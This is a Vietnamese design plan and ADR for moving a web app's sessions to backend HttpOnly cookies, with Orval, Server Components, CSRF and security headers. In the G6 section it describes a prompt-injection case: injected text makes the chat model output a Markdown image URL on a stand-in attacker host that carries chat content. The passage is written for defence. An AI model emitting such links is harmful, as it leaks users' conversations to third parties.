# Kế hoạch: cookie phiên do backend giữ, Server Component và Orval

Trạng thái: **đã triển khai các phần chính** (cookie access HttpOnly, `proxy.ts`, Orval, Playwright, MSW, CI đều có trong code). Mục 1 mô tả hiện trạng *trước* khi làm. Viết ngày 2026-12-08.
Thay thế `docs/frontend-bff-migration-plan.md` (đã xóa, vì quyết định BFF thật bị bỏ).

Nguồn của kế hoạch: ba tư vấn độc lập về phương án BFF (architect, devsecops, architecture reviewer), tư vấn của architect về phương án A (khuyến nghị **A**, kèm các điều kiện đã đưa vào dưới đây), và đọc lại code.

## 0. Quyết định

| # | Quyết định |
|---|---|
| 1 | **Không dùng BFF.** FastAPI giữ phiên bằng cookie HttpOnly, kể cả access token. Trình duyệt vẫn gọi `/api/v1` cùng origin qua `rewrites` của Next nên cookie tự đi theo. Next không giữ phiên, không có Redis và không có proxy riêng. |
| 2 | **Orval thay hẳn `openapi-typescript`**, sinh client, hook TanStack Query và schema Zod. |
| 3 | `features/chat` giữ lõi tương tác là Client Component. Khung, kiểm tra phiên và dữ liệu ban đầu chuyển lên server. |

## 1. Hiện trạng (đã kiểm tra trong code)

| Chủ đề | Hiện tại | Nguồn |
|---|---|---|
| Client Component | 121 trong 174 file `.tsx` có `"use client"`. | `frontend/src` |
| Cổng đăng nhập | `AuthGate` là Client Component bọc layout `(app)`. | `features/auth/components/auth-gate.tsx` |
| Access token | JWT, giữ trong bộ nhớ JS. `login`, `refresh`, `session` trả `access_token` trong JSON. Backend đọc token từ header `Authorization: Bearer` (`HTTPBearer`). | `lib/auth/session.ts`, `common/dependencies/auth.py`, `modules/auth/schemas.py` |
| Refresh token | Cookie HttpOnly `refresh_token` + `remember_login`, `SameSite=Strict`, **path `/api/v1/auth`**. Xoay mỗi lần refresh; dùng lại token đã tiêu thụ quá `refresh_reuse_grace_seconds` (mặc định 10 giây) thì thu hồi cả họ phiên. | `modules/auth/router.py`, `service.py`, `settings.py` |
| Khi tải trang | Client gọi `POST /api/v1/auth/session` (refresh + hồ sơ + workspaces). | `router.py` |
| Gọi API | Trình duyệt gọi `/api/v1/*` trên origin của Next, Next chuyển tiếp bằng `rewrites`. Chưa có Route Handler hay `proxy.ts`. | `next.config.ts` |
| Chat | `ChatAgent` kế thừa `HttpAgent` của `@ag-ui/client`, truyền `fetch: authorizedFetch` (gắn Bearer từ bộ nhớ). 5 endpoint SSE. `compress: false`. | `features/chat/agent/chat-agent.ts` |
| Upload, download | Presigned PUT thẳng lên object storage (`credentials: "omit"`); download trả link ngắn hạn. Không có multipart qua API. | `lib/storage/upload.ts`, `backend/.../files/router.py` |
| CSRF | Chỉ `refresh` và `session` gọi `_require_trusted_origin`; nó cho qua khi thiếu `Origin`. Các endpoint khác dựa vào việc Bearer không tự đính kèm. | `router.py` |
| CORS | `allow_credentials=True`, `allow_methods` và `allow_headers` là `*`. | `main.py` |
| Hợp đồng API | `openapi-typescript`. 8 file import kiểu sinh sẵn, 9 file `features/*/api/*.ts`, 12 file dùng hook TanStack Query, 4 file `*.schema.ts` Zod viết tay. Backend chưa đặt `generate_unique_id_function`. | `frontend/package.json`, `backend/src/app/main.py` |
| Cấu hình Next | `strict: true`; `cacheComponents` và `partialPrefetching` bật; chưa có `output: "standalone"`, CSP hay header bảo mật. | `tsconfig.json`, `next.config.ts` |
| Hạ tầng kiểm thử | Vitest có. Chưa có Playwright, MSW, CI. | `package.json` |

## 2. Thiết kế phương án A

### 2.1 Cookie
- **Cookie access mới** (ví dụ `access_token`): HttpOnly, `Secure` theo `cookie_secure`, `SameSite=Lax`, `Path=/`.
  - `Lax` chứ không phải `Strict`, để link vào từ email (đặt lại mật khẩu, lời mời, `/s/[token]`) vẫn mang cookie.
  - `Path=/` để Next đọc được khi render trang. Tên có tiền tố `__Host-` chỉ dùng được khi chạy HTTPS (không dùng ở dev HTTP).
  - Thời hạn cookie bằng thời hạn phiên refresh, **dài hơn JWT bên trong** (JWT sống 15 phút). Nhờ vậy server nhìn thấy "có phiên" ngay cả khi JWT đã hết hạn.
- Cookie refresh giữ nguyên (path `/api/v1/auth`, `SameSite=Strict`). Vì path hẹp nên **server render không thấy nó**; đó là lý do cần cookie access sống lâu.
- **Quyết định mở (chọn ở G3):** để server phân biệt "JWT hết hạn" với "chưa đăng nhập" có hai cách. (1) Cookie access sống bằng phiên refresh như trên, server coi mọi cookie còn đó là "có phiên"; ít cookie hơn, nhưng cookie chứa JWT hết hạn nằm lại tới 30 ngày (vô hại, vì backend từ chối). (2) Cookie access sống bằng đúng JWT (trình duyệt tự bỏ khi hết hạn) và thêm cookie `session_hint` không bí mật, `Path=/`, sống bằng phiên refresh, đặt và xóa cùng cookie refresh. Cách (2) là đề xuất của architect; cách (1) là mặc định của kế hoạch này vì ít thành phần hơn. Cả hai cho cùng hành vi cho người dùng.

### 2.2 Backend nhận token
- `current_user` và `optional_user` đọc token từ `Authorization: Bearer` trước, nếu không có thì từ cookie access. Header thắng khi có cả hai. Client không phải trình duyệt (loadtest, `chat_eval`, test) vẫn dùng Bearer, không đổi.
- `optional_user` hiện coi token gửi lên mà sai là lỗi 401. Với cookie, người đã đăng nhập mở trang công khai `/s/[token]` khi JWT hết hạn sẽ bị 401. **Token lấy từ cookie mà hết hạn hoặc không hợp lệ phải được coi là ẩn danh.**

### 2.3 Chế độ trình duyệt và JSON
- `login`, `refresh`, `session` đặt cookie access. Với yêu cầu mang header `X-Session-Mode: cookie` (frontend luôn gửi), backend **bỏ `access_token` khỏi JSON**; yêu cầu không có header giữ hành vi cũ. Đây là điều kiện để "không có token trong JS" thành hiện thực.

### 2.4 CSRF
Cookie access tự đính kèm nên mọi endpoint thay đổi dữ liệu phải chống CSRF, **chỉ khi token đến từ cookie** (Bearer thì miễn):
- Từ chối nếu `Sec-Fetch-Site` có mặt mà không phải `same-origin`.
- Nếu có `Origin`: phải nằm trong `allowed_origins`, so khớp chính xác; từ chối `Origin: null`.
- Nếu thiếu cả hai header trên một request thay đổi dữ liệu: từ chối.
- Triển khai thành một dependency dùng chung (không sửa từng router), có test theo ma trận.

### 2.5 Đăng xuất
Backend `logout` hiện cần access token còn hạn (`CurrentUser`); nếu token đã hết hạn thì refresh token sống tiếp 30 ngày. Phải cho `logout` và `logout-all` chạy được bằng refresh cookie, và xóa cả hai cookie.

### 2.6 Server Component
- Server đọc access token từ `cookies()` rồi gọi FastAPI bằng `Authorization: Bearer` và `BACKEND_URL` tuyệt đối (biến chỉ có ở server). **Không chuyển tiếp cookie**: request server-to-server đi theo nhánh Bearer, không dính quy tắc CSRF của nhánh cookie.
- **Server không refresh token.** Gặp 401 thì bỏ qua prefetch, render khung, để trình duyệt refresh rồi lấy dữ liệu. Nhờ đó tránh lỗi thu hồi phiên do refresh song song.
- Cổng đăng nhập ở layout `(app)`: không có cookie phiên thì chuyển tới `/login`; có cookie (kể cả JWT đã hết hạn) thì render khung.
- Trải nghiệm khi để tab rảnh quá 15 phút: có một nhịp skeleton rồi dữ liệu hiện ra sau khi trình duyệt refresh. Không tệ hơn hiện tại (hôm nay mọi lần tải trang đều gọi `/auth/session` trước). Skeleton phải khớp khung thật để không bị layout shift.
- Tùy chọn về sau: nếu nhịp skeleton gây phiền, cho `proxy.ts` refresh trước khi render. Việc đó đòi hỏi cookie refresh có mặt ở path `/` và dựa vào grace 10 giây khi nhiều request song song; chưa làm ngay.

### 2.7 Transport phía trình duyệt
- Một `mutator` Orval hai biến thể: trình duyệt (`/api/v1` cùng origin, header `X-Session-Mode`, gặp 401 thì refresh một lần dùng chung rồi thử lại) và server (`BACKEND_URL`, gắn Bearer lấy từ cookie, không refresh).
- `chat-agent.ts` và 5 endpoint SSE **nằm ngoài Orval** (OpenAPI không mô tả được luồng sự kiện). `ChatAgent` dùng `fetch` thường, cookie tự đi theo, giữ logic refresh-thử-lại.
- Upload vẫn là presigned PUT trực tiếp, không đi qua mutator.

### 2.8 Zod
- Orval chỉ sinh Zod cho **body request**. Zod viết tay của form (`*.schema.ts`) giữ lại khi có thông báo lỗi tiếng Việt hay ràng buộc UX; có thể mở rộng bằng schema sinh ra (`.extend`/`.refine`).

## 3. Các giai đoạn

Mỗi giai đoạn có thể dừng độc lập. Sau mỗi giai đoạn chạy `pnpm typecheck`, `pnpm lint`, `pnpm test`, `pnpm build` ở frontend và `ruff check`, `pyrefly check`, `pytest` ở backend.

### G0. Nền tảng (rủi ro thấp, làm song song được) — **đã xong**
Ba việc đầu **không phụ thuộc phương án A**, làm trước (ý kiến architect):
- Backend: xác minh `request.client.host` thật sau `rewrites` và cấu hình uvicorn `--forwarded-allow-ips`. Kết quả: Next không tự thêm `X-Forwarded-For`, cần reverse proxy đáng tin ghi đè trước Next (mục 4, `van-hanh.md`).
- Backend: thêm `generate_unique_id_function` (tên `<tag>_<name>`, `app/common/openapi.py`) kèm test `tests/api/test_openapi.py` rằng `operationId` duy nhất, không chứa path và ổn định. Làm **trước** G1.
- Backend: thay `_require_trusted_origin` bằng `require_same_origin` (`app/common/dependencies/csrf.py`) theo quy tắc ở mục 2.4, áp cho `refresh` và `session`; có test ma trận 12 trường hợp. Fixture `client` của test gửi `Origin` như một trang của ta.
- Frontend: `output: "standalone"`; Playwright (`playwright.config.ts`, `e2e/`, script `pnpm e2e`, chạy bản build standalone) và MSW (`src/test/msw.ts`, bật theo từng file test); workflow CI `.github/workflows/ci.yml` (backend, frontend, e2e). `vitest.config.ts` đổi thành `.mts` để hết cảnh báo.
- Thử nghiệm Orval và `cacheComponents`: kết quả ở mục 4. Orval đã được thêm làm devDependency, chưa có cấu hình thật (làm ở G1).

### G1. Chuyển sang Orval (hành vi chưa đổi) — **đã xong**
- `orval.config.ts`: input là `openapi.json` do backend sinh, output chia theo tag, client `react-query`, Zod cho body request, `mutator` hai biến thể (biến thể trình duyệt vẫn dùng Bearer trong bộ nhớ như hiện tại).
- Chuyển từng feature (auth, workspaces, organizations, chat/folders, chat/conversations, chat/files, shares, admin), mỗi feature một lần. Bảng ánh xạ tag của OpenAPI sang feature phải lập trước.
- Cuối giai đoạn: gỡ `openapi-typescript`, `src/generated/api/schema.ts` và script `generate:api` cũ; script mới chạy Orval; CI kiểm tra mã sinh khớp OpenAPI.
- Tiêu chí: không còn import từ `generated/api/schema`; test và build qua.

Kết quả thực tế và chỗ khác với kế hoạch ban đầu:
- `orval.config.ts` sinh hai đầu ra: `src/generated/api/hooks` (hàm và hook, kèm `model/` cho kiểu) và `src/generated/api/zod` (chỉ body request, Zod 4). Mã sinh được commit; `pnpm generate:api` sinh lại có tính xác định, và job `contract` trong CI chạy lại rồi `git diff --exit-code`.
- Mutator duy nhất là `src/lib/api/orval-fetch.ts` (`apiFetch`), dùng chung `fetchOk` của `lib/api/client.ts` nên giữ nguyên phiên, refresh một lần dùng chung và `ApiError`. Hàm sinh ra trả về dữ liệu thuần (`includeHttpResponseReturnType: false`).
- Năm endpoint SSE bị loại bởi `orval/drop-streams.mjs`; `chat-agent.ts` vẫn viết tay.
- **Các hook của feature được giữ nguyên.** Chúng mã hóa ngữ nghĩa cache mà khóa mặc định của hook sinh ra (`["/api/v1/...", params]`) sẽ phá: cây khóa theo workspace (`chatKeys`), `removeQueries` theo tiền tố khi đổi workspace, phiên chỉ tải một lần. Thay vào đó, 9 file `features/*/api/*.ts` giờ gọi hàm sinh sẵn và 6 file kiểu dùng mô hình sinh sẵn; hook sinh ra có sẵn cho mã mới và nhận `query.queryKey` nếu cần dùng khóa riêng.
- `getHistory` truyền `undefined` thay vì `null` cho `from_turn_id`, vì mã sinh ra gửi `null` thành chuỗi `"null"`; token của share vẫn được `encodeURIComponent` vì URL sinh ra không mã hóa path.
- Zod viết tay của form được giữ. Thay vào đó có test hợp đồng (`auth.schema.contract.test.ts`) ràng buộc các giới hạn trong form (độ dài tên, mật khẩu) với hằng số trong schema sinh ra, nên đổi giới hạn ở backend sẽ làm test này hỏng sau `pnpm generate:api`.
- Đã gỡ `openapi-typescript` và `src/generated/api/schema.ts`.

### G2. Server Component cho trang không cần đăng nhập — **đã xong**
- `app/(public)/s/[token]` và các trang `(auth)`: lấy dữ liệu ở server bằng biến thể server của `mutator`, chỉ form là Client Component; thêm `metadata` đúng.
- Tiêu chí: trang chia sẻ có nội dung trong HTML đầu tiên.

Kết quả thực tế:
- `lib/api/orval-fetch.ts` chạy được ở cả hai nơi: trình duyệt như cũ; server gọi thẳng `BACKEND_URL` (đọc lúc chạy, khác với đích của `rewrites` bị cố định lúc build), không có phiên, không refresh. Caller cần phiên (G5) truyền `headers` vào tham số cuối của hàm sinh ra.
- `/s/[token]`: server đọc bản **công khai** (ẩn danh) một lần cho mỗi request (`cache`, dùng chung giữa `generateMetadata` và trang), nạp vào cache TanStack Query qua `HydrationBoundary` dưới khóa ẩn danh. Liên kết chỉ dành cho thành viên tổ chức trả 404 cho lệnh gọi này nên trang render như cũ và client hỏi lại khi biết phiên; không lộ nội dung hay tiêu đề.
- `SharedChatScreen` hiện nội dung ngay khi cache đã có dữ liệu thay vì chờ `POST /auth/session`; chuyển từ bản ẩn danh sang bản của thành viên giữ nội dung đang hiện (`placeholderData`, chỉ từ khóa ẩn danh, không bao giờ từ người dùng này sang người dùng khác).
- Metadata: `title` theo cuộc trò chuyện, `robots: noindex`, `referrer: no-referrer`; các trang `(auth)` có `title` riêng qua `title.template`.
- Test E2E (`e2e/share.spec.ts`, backend giả `e2e/mock-backend.mjs` cho các lệnh gọi phía server): HTML đầu tiên có tiêu đề, nội dung và meta; link chỉ dành cho thành viên không lộ gì; trình duyệt hiện nội dung và nút "Đăng nhập để hỏi tiếp".
- Các trang `(auth)` vốn đã là Server Component bọc form client và được prerender tĩnh (○), nên không cần đổi thêm ngoài metadata.

### G3. Backend: cookie phiên (cộng thêm, tương thích ngược) — **đã xong**
- Cookie access, đọc cookie hoặc Bearer ở `current_user` và `optional_user`, `X-Session-Mode`, dependency CSRF, `logout` bằng refresh cookie.
- Mặc định hành vi cũ giữ nguyên, nên có thể phát hành trước khi frontend đổi; chế độ cookie chỉ bật khi client gửi `X-Session-Mode`. Có thể thêm một cờ cấu hình, mặc định tắt, nếu muốn chủ động bật ở production.
- Việc phải rà: không có `GET` nào có tác dụng phụ, vì `GET` không bị kiểm CSRF (đã rà xong, xem kết quả bên dưới).

Kết quả thực tế:
- Cookie `access_token` (`HttpOnly`, `SameSite=Lax`, `Path=/`), sống bằng phiên refresh (cách 1 của mục 2.1; chưa dùng `session_hint`). Chế độ cookie bật bằng header `X-Session-Mode: cookie`; thiếu header thì hành vi cũ nguyên vẹn, nên chưa cần cờ cấu hình.
- `TokenResponse.access_token` thành `str | None` (rõ ràng thay vì chuỗi rỗng); ở chế độ cookie nó là `null`. Client frontend đã sinh lại, và `use-session`, `use-auth-mutations` chỉ lưu token khi có.
- Chống CSRF đặt ngay trong `current_user` (một chỗ cho mọi endpoint): chỉ áp khi token đến từ cookie và method đổi dữ liệu. `optional_user` coi cookie hết hạn hoặc sai là ẩn danh, còn Bearer sai vẫn là 401.
- `logout` và `logout-all` chạy được bằng refresh cookie khi access token đã hết hạn (`AuthService.logout_by_refresh_token`), xóa cả ba cookie, và yêu cầu `require_same_origin` khi không dùng Bearer. Trước đây chúng trả 401 khi token hết hạn và để refresh token sống tiếp.
- 23 test mới (`tests/api/auth/test_cookie_session.py`), toàn bộ backend 332 test qua.
- Đã rà cả 23 `GET` của OpenAPI: tất cả chỉ đọc. `commit()` trong `ConversationService.export` chỉ để đóng transaction đọc trước khi stream. Quy tắc "`GET` không được có tác dụng phụ" đã được ghi vào `backend/AGENTS.md` mục 12.
- Test (pytest, đặt `refresh_reuse_grace_seconds=0` ở test về refresh): ma trận CSRF; `optional_user` với cookie hết hạn trả ẩn danh; `logout` khi access token đã hết hạn vẫn thu hồi họ phiên; Bearer vẫn chạy; ở chế độ cookie JSON không chứa `access_token`.

### G4. Frontend chuyển sang cookie — **đã xong**
- Bỏ lưu token trong `lib/auth/session.ts`; `mutator` trình duyệt gửi `X-Session-Mode: cookie`, gặp 401 thì gọi refresh một lần dùng chung rồi thử lại; `ChatAgent` dùng `fetch` thường.
- Thay `AuthGate` client bằng cổng ở layout server (mục 2.6).
- Tiêu chí (kiểm bằng Playwright): sau đăng nhập, không có chuỗi token trong `document.cookie`, `localStorage`, `sessionStorage`, DOM; tải lại trang `(app)` khi có cookie không nháy màn hình đăng nhập; access token hết hạn giữa chừng thì request tiếp theo tự refresh và thành công; luồng chat (gửi, dừng, kết nối lại) chạy.
- Chuyển đổi: lần triển khai đầu, người dùng cũ chưa có cookie access nên bị chuyển tới `/login` **một lần** (cookie refresh cũ vẫn còn nhưng server không nhìn thấy). Đây là giả định cần xác nhận.
- Rollback: hoàn tác frontend; backend vẫn hỗ trợ Bearer nên không phải đổi gì.

Kết quả thực tế và chỗ khác với dự kiến:
- `lib/auth/session.ts` không còn token: chỉ còn cờ "tab này đã đăng nhập" (`isSignedIn`, `markSignedIn`, `markSignedOut`) để quyết định một 401 có đáng refresh không. `lib/api/client.ts` gửi `X-Session-Mode: cookie` và `credentials: "include"` cho mọi request (kể cả `ChatAgent`, vì nó dùng `authorizedFetch`), refresh một lần dùng chung rồi thử lại, không còn `Authorization`.
- **Cổng đăng nhập dùng `proxy.ts`, không dùng layout server.** `src/proxy.ts` chuyển người không có cookie `access_token` tới `/login?next=...` trước khi trang `(app)` render (chỉ để UX; cookie có mặt không chứng minh gì). `AuthGate` client được giữ vì nó còn việc mở phiên (`POST /auth/session` để lấy người dùng và workspace) và phản ứng khi phiên hết hạn; G5 sẽ làm phần này ở server. Lý do không dùng layout: layout server không biết đường dẫn hiện tại để dựng `?next=`.
- Test: đơn vị (`client.test.ts`, `client.msw.test.ts`, `chat-agent.test.ts`) viết lại theo ngữ nghĩa cookie; 5 test E2E mới (`e2e/session.spec.ts`, backend giả có trạng thái) cho: token không có trong cookie đọc được, `localStorage`, `sessionStorage`, DOM và mọi JSON; tải lại không qua `/login`; token hết hạn tự được làm mới; đăng xuất xóa cookie và lần truy cập sau về `/login`; người chưa đăng nhập bị chuyển trước khi app tải và không gọi `/auth/session`.
- **Đã kiểm chứng trên stack thật** (Postgres tạm của bộ test, backend thật, Next đã build, trình duyệt thật; một lần, không nằm trong CI): cookie đúng thuộc tính qua `rewrites`; JSON không có token; chống CSRF qua `rewrites` (origin lạ và thiếu origin bị `403`, origin của trang qua được); token hết hạn thật (TTL 1 phút) thì app tự `401 → refresh 200 → thử lại 200` mà không về trang đăng nhập; đăng xuất xóa cả ba cookie và refresh cookie cũ bị `401`.
- **Chưa kiểm tra:** luồng chat (gửi, dừng, kết nối lại) qua cookie trên stack thật. Đường đi giống nhau (cùng `authorizedFetch`) và có test đơn vị, nhưng SSE qua cookie chưa chạy end-to-end.
- Lần triển khai đầu, người dùng đang đăng nhập bị chuyển tới `/login` một lần (giả định đã nêu ở trên; chưa được bạn xác nhận).

### G5. Dữ liệu ban đầu từ server — **đã xong**
- Layout và trang `(app)` nạp trước workspace, danh sách hội thoại và lịch sử bằng hàm query do Orval sinh, truyền qua `HydrationBoundary`; một `QueryClient` mới cho mỗi request; mọi chỗ gọi `cookies()` nằm trong `Suspense`.
- Gặp 401 thì bỏ prefetch (mục 2.6).

Kết quả thực tế:
- `(app)/layout.tsx`: `SessionBoundary` (Server Component trong `Suspense`) đọc người dùng và workspace bằng `Authorization: Bearer` lấy từ cookie (`lib/auth/server.ts`, `features/auth/server.ts`, có `server-only`), nạp vào cache dưới `sessionKey` và `workspaceKeys.all`, truyền qua `HydrationBoundary` với một `QueryClient` mới cho mỗi request. Kết quả: HTML đầu tiên đã có khung app và menu người dùng, và trình duyệt **không gọi `POST /auth/session`** khi tải lại (xác nhận bằng bộ đếm của backend giả).
- `c/[conversationId]/page.tsx`: nạp trước metadata và lịch sử (nhánh `?t=` nếu có) dưới `chatKeys.conversation` và `chatKeys.history`; nội dung hội thoại có trong HTML đầu tiên.
- Gặp 401 (token hết hạn) hoặc không có cookie thì không nạp gì và màn hình chạy như trước: trình duyệt mở phiên và tải dữ liệu. Server không bao giờ refresh.
- Phải tách `sessionKey`, `workspaceKeys`, `chatKeys` ra module thường (`utils/*-keys.ts`), vì module có `"use client"` chỉ cho Server Component một tham chiếu client, không gọi được. Các hook vẫn xuất lại để không đổi nơi dùng.
- `useSession` gọi `markSignedIn()` khi có dữ liệu, vì một phiên do server mở không chạy `queryFn`; nếu không, một 401 sau đó sẽ không được làm mới.
- Chưa nạp trước: danh sách hội thoại trong sidebar và thư mục (workspace đang chọn lưu ở client nên server chưa biết), lịch sử khi mở một nhánh khác.
- Test E2E mới: HTML đầu tiên của app có người dùng và khung; tải lại không gọi `/auth/session`; hội thoại có trong HTML và chỉ đọc một lần; token hết hạn vẫn cho trang chạy.

### G6. Siết an toàn — **đã xong một phần**
- CSP với nonce (chạy chế độ báo cáo trước, rồi bật thật), HSTS, `nosniff`, `Referrer-Policy`, `frame-ancestors 'none'`; trang `/s/[token]` dùng `Referrer-Policy: no-referrer`.
- Bề mặt XSS của dự án lớn hơn bình thường: chat hiển thị Markdown do mô hình sinh và nội dung chia sẻ qua `/s/[token]`. Cần rà việc làm sạch Markdown cùng với CSP; đây là lý do cookie HttpOnly có giá trị thật.
- Thu hẹp CORS (`allow_methods`, `allow_headers`, `allowed_origins` chỉ còn origin của Next) khi không còn gọi chéo origin.
- Backend không được truy cập trực tiếp từ Internet nếu có thể.
- Kiểm tra topology triển khai: `request.client.host` và `--forwarded-allow-ips` cho rate limit theo IP (xem mục 4).

Kết quả thực tế:
- **Đã làm:** header bảo mật trong `next.config.ts` (`X-Content-Type-Options`, `X-Frame-Options`, `Referrer-Policy`, `Strict-Transport-Security`, `Permissions-Policy`, `Cross-Origin-Opener-Policy` và một CSP gồm `frame-ancestors`, `base-uri`, `object-src`, `form-action`), có test E2E trên `/login` và `/s/...`; CORS của backend thu hẹp về đúng các method và header app dùng (gồm `X-Session-Mode`); ghi chú vận hành vào `docs/chat_development/van-hanh.md` (cùng site, `COOKIE_SECURE`, `ALLOWED_ORIGINS`, backend không lộ ra Internet); comment ở `config/env.ts` và `.env.example` nói rõ cookie chỉ chạy khi trang và API cùng site.
- **Chưa làm: `script-src`.** Theo tài liệu Next, nonce chỉ được áp lúc render một request, nên một CSP theo nonce buộc mọi trang render động và bỏ các khung prerender (`cacheComponents`). Hướng tương thích với trang tĩnh là SRI (`experimental.sri`, hash lúc build), chưa thử với Turbopack và `cacheComponents`. Đây là việc đáng thử riêng.
- **Cần bạn quyết: ảnh Markdown từ mô hình.** `Streamdown` mặc định lọc HTML và URL nguy hiểm (`raw`, `sanitize`, `harden`) nên không có XSS qua Markdown, nhưng `harden` mặc định cho phép ảnh từ **mọi domain**. Một tài liệu độc hại trong ngữ cảnh có thể khiến mô hình chèn `![](https://kẻ-tấn-công/?q=<nội dung chat>)` và trình duyệt tự gửi nội dung đó đi khi tải ảnh. Cách chặn: `allowedImagePrefixes` của `rehype-harden` (hoặc `img-src` trong CSP) giới hạn về origin của app và của kho lưu trữ tệp. Chưa bật vì nó đổi hành vi hiển thị ảnh ngoài trong câu trả lời.
- **Chưa kiểm tra:** `Secure` trên `http://localhost` (Safari), `partialPrefetching` với cookie hết hạn.

## 4. Điểm cần kiểm chứng

Đã kiểm chứng ở G0 (2026-12-08):

- **Nhiều `Set-Cookie` qua `rewrites`: đúng.** Ba cookie (một `Path=/`, hai `Path=/api/v1/auth`) đi qua nguyên vẹn; `Cookie` và `Origin` tới backend nguyên vẹn. Thử với một backend giả phía sau Next 16.5 đã build.
- **`X-Forwarded-For`: Next không tự thêm**, chỉ chuyển tiếp nguyên văn giá trị nhận được (và đặt `X-Forwarded-Host`). Phải có reverse proxy đáng tin ghi đè `X-Forwarded-For` trước Next. Đã ghi vào `docs/chat_development/van-hanh.md`.
- **`BACKEND_URL` được đọc lúc build**, không phải lúc chạy: đích của `rewrites` bị cố định trong bản build.
- **`cacheComponents` với `cookies()`:** gọi `cookies()` ngoài `<Suspense>` làm hỏng `pnpm build`; đặt trong `<Suspense>` thì route được prerender một phần (◐), phần đọc cookie được stream theo từng request, phản hồi có `Cache-Control: private, no-store`, và người ẩn danh với người có cookie thấy kết quả khác nhau. Không thấy rò dữ liệu giữa các cookie.
- **Orval 8.52:** sinh được hook TanStack Query (`useFoldersCreateFolder`, `useAuthenticationLogin`, `useFoldersListFolders`...), schema Zod 4 (`zod.email()`), chỉ cho body request (`override.zod.generate`), và mã sinh biên dịch sạch dưới `strict`. 5 endpoint SSE bị loại bằng `input.override.transformer` (lọc theo tag không đủ, vì chúng nằm cùng tag `Conversations` với endpoint thường). Mutator kiểu fetch trả `{ data, status, headers }`.

Còn mở:

- `Secure` trên `http://localhost` (Safari); tiền tố `__Host-` chỉ dùng được khi `cookie_secure` bật.
- Đăng xuất xóa đủ mọi cookie đúng path và thuộc tính (lệch là cookie còn sót).
- `partialPrefetching` có gây prefetch kèm cookie hết hạn bất ngờ hay không.
- CI chưa được chạy ở đâu cả. `.github/workflows/ci.yml` (GitHub Actions) và `.gitlab-ci.yml` (GitLab, remote hiện tại) có cùng bốn job: backend, frontend, e2e, contract. Chưa xác nhận: các phiên bản action (`checkout@v4`, `setup-uv@v6`, `pnpm/action-setup@v4`, `setup-node@v4`), cách cài PostgreSQL 18 qua PGDG, tag ảnh `mcr.microsoft.com/playwright:v1.65.2-noble`, và việc runner GitLab có chạy được `initdb` bằng người dùng thường (job backend tạo người dùng `ci` vì `initdb` từ chối chạy bằng root).

## 5. ADR: cookie phiên do backend giữ thay vì BFF

- **Context.** Mục tiêu là trình duyệt không giữ token trong JS. Backend đã hoàn chỉnh về xác thực, phân quyền, rate limit, thu hồi phiên và SSE. Phương án BFF thật bị ba tư vấn chỉ ra chi phí cao: kho phiên Redis phía Next, khóa refresh (backend thu hồi cả phiên khi dùng lại refresh token), proxy catch-all cho SSE, CSRF và open proxy phải tự chống, rate limit theo IP bị gom, sửa backend để Next nhận được refresh token.
- **Decision.** Backend đặt access token trong cookie HttpOnly. Trình duyệt gọi qua `rewrites` cùng origin. Server Component chuyển cookie sang backend và không refresh.
- **Consequences.** Tốt: không có kho phiên, khóa hay proxy mới; SSE chat giữ nguyên đường đi; refresh luôn do trình duyệt thực hiện nên không có đua refresh phía server; phát hành từng bước, tương thích ngược; Server Component dùng được ngay. Xấu: mọi endpoint ghi dữ liệu phải chống CSRF (rủi ro mới, thay cho việc Bearer không tự đính kèm); XSS vẫn gọi được API thay người dùng (mức bảo vệ tương đương BFF); lần chuyển đổi đầu người dùng phải đăng nhập lại; cần sửa backend và test.
- **Alternatives rejected.** (C) BFF thật: chi phí và rủi ro nêu trên. (B) giữ nguyên, access token trong bộ nhớ JS: đơn giản nhất nhưng bỏ mục tiêu "không token trong JS" và không cho Server Component biết người dùng. Backend đọc cookie cho SSE riêng, hay gateway chèn bearer: thêm một thành phần mà không có lợi so với A.
